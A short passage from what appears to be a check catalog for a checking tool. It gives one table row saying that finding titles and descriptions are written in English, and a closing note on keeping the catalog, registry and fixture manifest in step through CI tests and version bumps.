| A-8 | **Finding language.** PRD S-11 proposes English text in the MVP. | Check titles and descriptions are written in English (this catalog is the source); IDs, patterns and thresholds are language-independent. |

---

*This catalog is a living document. Adding or removing a check or changing its logic is done by updating the registry file, this document and the fixture manifest in the same PR (`test_catalog_contract.py` catches inconsistencies in CI). Every logic change increments the check's `version` field.*
